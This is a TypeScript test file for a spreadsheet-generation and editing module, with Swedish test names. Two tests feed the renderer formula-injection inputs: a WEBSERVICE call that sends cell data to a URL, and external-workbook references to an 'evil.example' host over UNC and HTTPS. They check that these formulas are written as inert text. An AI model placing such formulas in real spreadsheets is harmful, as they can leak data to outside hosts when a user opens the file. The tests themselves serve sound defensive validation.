import { test } from 'node:test';
import assert from 'node:assert/strict';
import ExcelJS from 'exceljs';
import { applyDocumentOps, documentForModel } from './doc-edit';
import { sheetFormulaErrors } from './sheet-edit';
import { renderPreviewSvg } from './preview';
import { renderXlsx } from './render-xlsx';
import { validateDocumentSpec } from './validate';
import type { DocumentSpec } from './types';

function workbook(): DocumentSpec {
  const v = validateDocumentSpec({
    kind: 'xlsx',
    title: 'Portfölj 2026',
    sheets: [
      {
        name: 'Bolag',
        kpis: [{ label: 'Bolag', value: '3' }],
        columns: [{ key: 'namn', label: 'Bolag' }, { key: 'oms', label: 'Omsättning', type: 'currency' }, { key: 'anst', label: 'Anställda', type: 'number' }],
        rows: [['Alfa', 1200000, 4], ['Beta', '800 000', 2], ['Gamma', 2500000, 9]],
        totals: ['Summa', 4500000, 15]
      }
    ]
  });
  assert.ok(v.ok);
  return v.spec;
}

const ops = (spec: DocumentSpec, list: unknown[]) => {
  const res = applyDocumentOps(spec, list);
  if (!res.ok) throw new Error(res.error);
  return res;
};

test('validatorn: talsträngar blir tal, summaraden blir formler, nyckeltalen behålls', () => {
  const sheet = workbook().sheets![0];
  assert.equal(sheet.rows[1][1], 800000);
  assert.deepEqual(sheet.rows[3], ['Summa', '=SUM(B2:B4)', '=SUM(C2:C4)']);
  assert.equal(sheet.totals, undefined);
  assert.equal(sheet.kpis?.length, 1);
  assert.equal(sheet.columns[0].type, undefined);
});

test('chatten skriver celler, drar en formel nedåt och formaterar', () => {
  const res = ops(workbook(), [
    { op: 'set_cells', cells: { D1: 'Per anställd', D2: '=B2/C2' } },
    { op: 'fill', source: 'D2', target: 'D2:D4' },
    { op: 'format_cells', range: 'D:D', style: { format: 'currency', decimals: 0 } },
    { op: 'format_cells', range: 'A1:D1', style: { italic: true }, borders: 'bottom' }
  ]);
  const sheet = res.spec.sheets![0];
  assert.deepEqual(sheet.rows.slice(0, 3).map((r) => r[3]), ['=B2/C2', '=B3/C3', '=B4/C4']);
  assert.deepEqual(sheet.columns[3].style, { format: 'currency', decimals: 0 });
  assert.deepEqual(sheet.formats?.find((f) => f.range === 'A1:D1'), { range: 'A1:D1', italic: true, border: 'b' });
  assert.deepEqual(res.summary, ['skrev 2 celler', 'fyllde D2:D4', 'formaterade D:D', 'formaterade A1:D1']);
  assert.equal(sheetFormulaErrors(res.spec.sheets).length, 0);
});

test('nya rader hamnar före summaraden och räknas med', () => {
  const res = ops(workbook(), [{ op: 'append_rows', values: [['Delta', 500000, 1], ['Epsilon', '250 000', 3]] }]);
  const sheet = res.spec.sheets![0];
  assert.deepEqual(sheet.rows.map((r) => r[0]), ['Alfa', 'Beta', 'Gamma', 'Delta', 'Epsilon', 'Summa']);
  assert.equal(sheet.rows[4][1], 250000);
  assert.equal(sheet.rows[5][1], '=SUM(B2:B6)');
  const model = documentForModel(res.spec);
  assert.equal((model.items[0].formula_results as Record<string, string>).B7, '5 250 000 kr');
});

test('sortera, ta bort, infoga kolumn och byta bladnamn', () => {
  const res = ops(workbook(), [
    { op: 'sort_rows', column: 'B', descending: true },
    { op: 'delete_rows', at: '4' },
    { op: 'insert_columns', at: 'B', labels: ['Ort'] },
    { op: 'rename_sheet', name: 'Portfölj' }
  ]);
  const sheet = res.spec.sheets![0];
  assert.equal(sheet.name, 'Portfölj');
  assert.deepEqual(sheet.columns.map((c) => c.label), ['Bolag', 'Ort', 'Omsättning', 'Anställda']);
  assert.deepEqual(sheet.rows.map((r) => r[0]), ['Gamma', 'Alfa', 'Summa']);
  assert.equal(sheet.rows[2][2], '=SUM(C2:C3)');
});

test('fel i en celländring avbryter allt och säger vad som är fel', () => {
  const spec = workbook();
  const bad = (list: unknown[]) => {
    const res = applyDocumentOps(spec, list);
    assert.equal(res.ok, false);
    return res.ok ? '' : res.error;
  };
  assert.match(bad([{ op: 'set_cells', cells: { ZZZ9: 1 } }]), /största storlek/);
  assert.match(bad([{ op: 'set_cells', cells: { 'inte en cell': 1 } }]), /ingen cell/);
  assert.match(bad([{ op: 'fill', source: 'D2', target: 'A1:F9' }]), /ETT håll/);
  assert.match(bad([{ op: 'insert_rows', at: 1 }]), /rubrikraden/);
  assert.match(bad([{ op: 'sort_rows', column: 'Q' }]), /column måste/);
  assert.match(bad([{ op: 'set_cells', position: 3, cells: { A1: 1 } }]), /finns inte/);
  assert.match(bad([{ op: 'format_cells', range: 'A1' }]), /style/);
  const pptx = validateDocumentSpec({ kind: 'pptx', title: 'T', slides: [{ layout: 'content', bullets: ['a'] }] });
  assert.ok(pptx.ok);
  const res = applyDocumentOps(pptx.spec, [{ op: 'set_cells', cells: { A1: 1 } }]);
  assert.ok(!res.ok && /bara kalkylblad/.test(res.error));
});

test('chatten ser formler som text, vad de ger och vilka som ger fel', () => {
  const res = ops(workbook(), [{ op: 'set_cells', cells: { D2: '=B2/0', E2: '=OKÄND(1)' } }]);
  const model = documentForModel(res.spec);
  const item = model.items[0];
  assert.equal(item.first_row, 2);
  assert.equal((item.columns as Array<{ letter: string }>)[1].letter, 'B');
  assert.deepEqual(item.formula_errors, [
    { cell: 'D2', error: '#DIVISION/0!' },
    { cell: 'E2', error: '#NAMN?' }
  ]);
  assert.match(String(model.note), /set_cells/);
  assert.equal(sheetFormulaErrors(res.spec.sheets).length, 2);
});

test('ett stort blad läses i fönster om 40 rader', () => {
  const rows = Array.from({ length: 130 }, (_x, i) => [`Rad ${i + 2}`, i]);
  const v = validateDocumentSpec({ kind: 'xlsx', title: 'Stort', sheets: [{ name: 'S', columns: [{ label: 'Namn' }, { label: 'Tal' }], rows }] });
  assert.ok(v.ok);
  const first = documentForModel(v.spec).items[0];
  assert.equal((first.rows as unknown[]).length, 40);
  assert.equal(first.rows_total, 130);
  assert.equal(first.rows_truncated, true);
  const later = documentForModel(v.spec, [1], { rowStart: 101 }).items[0];
  assert.equal(later.first_row, 101);
  assert.deepEqual((later.rows as unknown[][])[0], ['Rad 101', 99]);
  assert.equal((later.rows as unknown[]).length, 31);
});

test('Excel-filen: cell A1 är A1, formler är formler, farliga formler blir text', async () => {
  const res = ops(workbook(), [
    { op: 'set_cells', cells: { D1: 'Andel', D2: '=B2/B$5', E1: 'Länk', E2: '=WEBSERVICE("https://exempel.se/?q="&A2)', F2: '=IFS(C2>3,"stor",TRUE,"liten")', A7: '2026-12-09' } },
    { op: 'format_cells', range: 'D2', style: { format: 'percent', decimals: 1, bold: true, fill: '#ebfafc' } }
  ]);
  const wb = new ExcelJS.Workbook();
  await wb.xlsx.load((await renderXlsx(res.spec)) as unknown as ArrayBuffer);
  assert.deepEqual(wb.worksheets.map((w) => w.name), ['Bolag', 'Om dokumentet']);
  const ws = wb.getWorksheet('Bolag')!;
  assert.equal(ws.getCell('A1').value, 'Bolag');
  assert.equal(ws.getCell('B2').value, 1200000);
  assert.equal(ws.getCell('B2').numFmt, '#,##0 "kr"');
  const sum = ws.getCell('B5').value as ExcelJS.CellFormulaValue;
  assert.equal(sum.formula, 'SUM(B2:B4)');
  assert.equal(sum.result, 4500000);
  const share = ws.getCell('D2');
  assert.equal((share.value as ExcelJS.CellFormulaValue).formula, 'B2/B$5');
  assert.equal(share.numFmt, '0.0 %');
  assert.equal(share.font.bold, true);
  assert.equal((share.fill as ExcelJS.FillPattern).fgColor?.argb, 'FFEBFAFC');
  // En funktion utanför katalogen skrivs aldrig som formel.
  assert.equal(ws.getCell('E2').value, '=WEBSERVICE("https://exempel.se/?q="&A2)');
  assert.equal((ws.getCell('F2').value as ExcelJS.CellFormulaValue).formula, '_xlfn.IFS(C2>3,"stor",TRUE,"liten")');
  assert.ok(ws.getCell('A7').value instanceof Date);
  assert.equal(ws.views[0].state, 'frozen');
  assert.equal(ws.autoFilter, 'A1:F4');
  const info = wb.getWorksheet('Om dokumentet')!;
  assert.equal(info.getCell('A1').value, 'Portfölj 2026');
  assert.match(String(info.getCell('A4').value), /Genererat av AI/);
});

test('förhandsbilden visar uträknade värden och ryms i kortet', () => {
  const svg = renderPreviewSvg(workbook());
  assert.match(svg, /KALKYLBLAD/);
  assert.match(svg, />Omsättning</);
  // Summaraden är en formel i strukturen — bilden visar resultatet.
  assert.match(svg, />4\s500\s000\skr</);
  assert.ok(!svg.includes('=SUM'));
  assert.ok(svg.length < 24_000);
});

test('Excel-filen: referenser till andra arbetsböcker och okända blad blir text', async () => {
  const res = ops(workbook(), [
    {
      op: 'set_cells',
      cells: {
        E2: "=1+'\\\\evil.example\\share\\[x.xlsx]S'!A1",
        E3: "=SUM('[1]S'!A1:A3)",
        E4: "='https://evil.example/[x.xlsx]S'!A1",
        E5: '=Saknas!A1',
        E6: '=Bolag!B2*2'
      }
    }
  ]);
  const wb = new ExcelJS.Workbook();
  await wb.xlsx.load((await renderXlsx(res.spec)) as unknown as ArrayBuffer);
  const ws = wb.getWorksheet('Bolag')!;
  for (const ref of ['E2', 'E3', 'E4', 'E5']) {
    assert.equal(typeof ws.getCell(ref).value, 'string', ref);
  }
  assert.equal((ws.getCell('E6').value as ExcelJS.CellFormulaValue).formula, 'Bolag!B2*2');
});
